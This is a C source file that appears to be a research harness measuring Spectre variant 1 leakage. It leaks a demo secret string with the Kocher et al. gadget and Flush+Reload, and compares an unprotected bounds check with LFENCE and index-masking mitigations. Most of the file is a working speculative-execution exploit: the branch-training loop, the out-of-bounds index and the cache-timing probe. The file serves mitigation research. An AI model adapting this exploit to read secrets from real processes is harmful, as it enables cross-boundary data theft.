// Spectre variant 1 measurement harness. Leaks the 40-byte secret with the
// gadget of Kocher et al. (2019, Appendix A) and records, for every byte and
// every round, which of the 256 probe lines Flush+Reload found cached. Three
// victims: the unprotected bounds check, the check followed by LFENCE, and
// the check followed by index masking in the style of the kernel's
// array_index_nospec(). Also records hit and miss latency histograms.
//
// Usage: leak MODE ROUNDS OUT.json      MODE: plain | lfence | mask
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <x86intrin.h>

unsigned int array1_size = 16;
uint8_t pad1[64];
uint8_t array1[160] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16};
uint8_t pad2[64];
uint8_t array2[256 * 4096];
const char *secret = "The Magic Words are Squeamish Ossifrage.";
uint8_t temp = 0;

__attribute__((noinline)) void victim_plain(size_t x) {
  if (x < array1_size) temp &= array2[array1[x] * 4096];
}
__attribute__((noinline)) void victim_lfence(size_t x) {
  if (x < array1_size) { _mm_lfence(); temp &= array2[array1[x] * 4096]; }
}
// mask is all ones when x < size and zero otherwise, computed without a branch,
// so a mispredicted check still loads array1[0] instead of array1[x].
__attribute__((noinline)) void victim_mask(size_t x) {
  size_t size = array1_size;
  if (x < size) {
    size_t mask = (size_t)((long)(x - size) >> 63);
    temp &= array2[array1[x & mask] * 4096];
  }
}

static inline uint64_t time_load(volatile uint8_t *p) {
  unsigned aux;
  uint64_t t0 = __rdtscp(&aux);
  (void)*p;
  return __rdtscp(&aux) - t0;
}
static int cmp(const void *a, const void *b) { uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b; return x < y ? -1 : x > y; }

enum { NCAL = 20000, HB = 400 };
static uint64_t hit[NCAL], miss[NCAL];
static int threshold;

int main(int argc, char **argv) {
  if (argc < 4) { fprintf(stderr, "usage: leak plain|lfence|mask ROUNDS OUT.json\n"); return 2; }
  void (*victim)(size_t) = !strcmp(argv[1], "lfence") ? victim_lfence : !strcmp(argv[1], "mask") ? victim_mask : victim_plain;
  int rounds = atoi(argv[2]);
  FILE *out = fopen(argv[3], "w");
  memset(array2, 1, sizeof array2);
  volatile uint8_t *p = &array2[0];
  for (int i = 0; i < NCAL; i++) { (void)*p; _mm_mfence(); hit[i] = time_load(p); }
  for (int i = 0; i < NCAL; i++) { _mm_clflush((void *)p); _mm_mfence(); miss[i] = time_load(p); }
  static int hh[HB], mh[HB];
  for (int i = 0; i < NCAL; i++) { hh[hit[i] < HB ? hit[i] : HB - 1]++; mh[miss[i] < HB ? miss[i] : HB - 1]++; }
  qsort(hit, NCAL, sizeof hit[0], cmp); qsort(miss, NCAL, sizeof miss[0], cmp);
  threshold = (int)((hit[NCAL / 2] + miss[NCAL / 2]) / 2);
  fprintf(out, "{\"mode\":\"%s\",\"rounds\":%d,\"threshold\":%d,\"hit_median\":%lu,\"miss_median\":%lu,", argv[1], rounds, threshold, hit[NCAL / 2], miss[NCAL / 2]);
  fprintf(out, "\"hit_hist\":["); for (int i = 0; i < HB; i++) fprintf(out, "%d%s", hh[i], i < HB - 1 ? "," : "");
  fprintf(out, "],\"miss_hist\":["); for (int i = 0; i < HB; i++) fprintf(out, "%d%s", mh[i], i < HB - 1 ? "," : "");
  fprintf(out, "],\"secret\":\"%s\",\"bytes\":[", secret);
  size_t base = (size_t)(secret - (const char *)array1), len = strlen(secret);
  for (size_t k = 0; k < len; k++) {
    size_t malicious_x = base + k;
    fprintf(out, "%s[", k ? "," : "");
    for (int t = rounds; t > 0; t--) {
      for (int i = 0; i < 256; i++) _mm_clflush(&array2[i * 4096]);
      size_t training_x = t % array1_size;
      for (int j = 29; j >= 0; j--) {
        _mm_clflush(&array1_size);
        for (volatile int z = 0; z < 100; z++) {}
        size_t x = ((j % 6) - 1) & ~0xFFFF;
        x = (x | (x >> 16));
        x = training_x ^ (x & (malicious_x ^ training_x));
        victim(x);
      }
      // probe; the training value array1[training_x] is excluded, as in the paper
      fprintf(out, "%s[", t == rounds ? "" : ",");
      int first = 1;
      for (int i = 0; i < 256; i++) {
        int mix = ((i * 167) + 13) & 255;
        if (time_load(&array2[mix * 4096]) <= (uint64_t)threshold && mix != array1[training_x]) {
          fprintf(out, "%s%d", first ? "" : ",", mix); first = 0;
        }
      }
      fprintf(out, "]");
    }
    fprintf(out, "]");
  }
  fprintf(out, "]}\n");
  fclose(out);
  return 0;
}
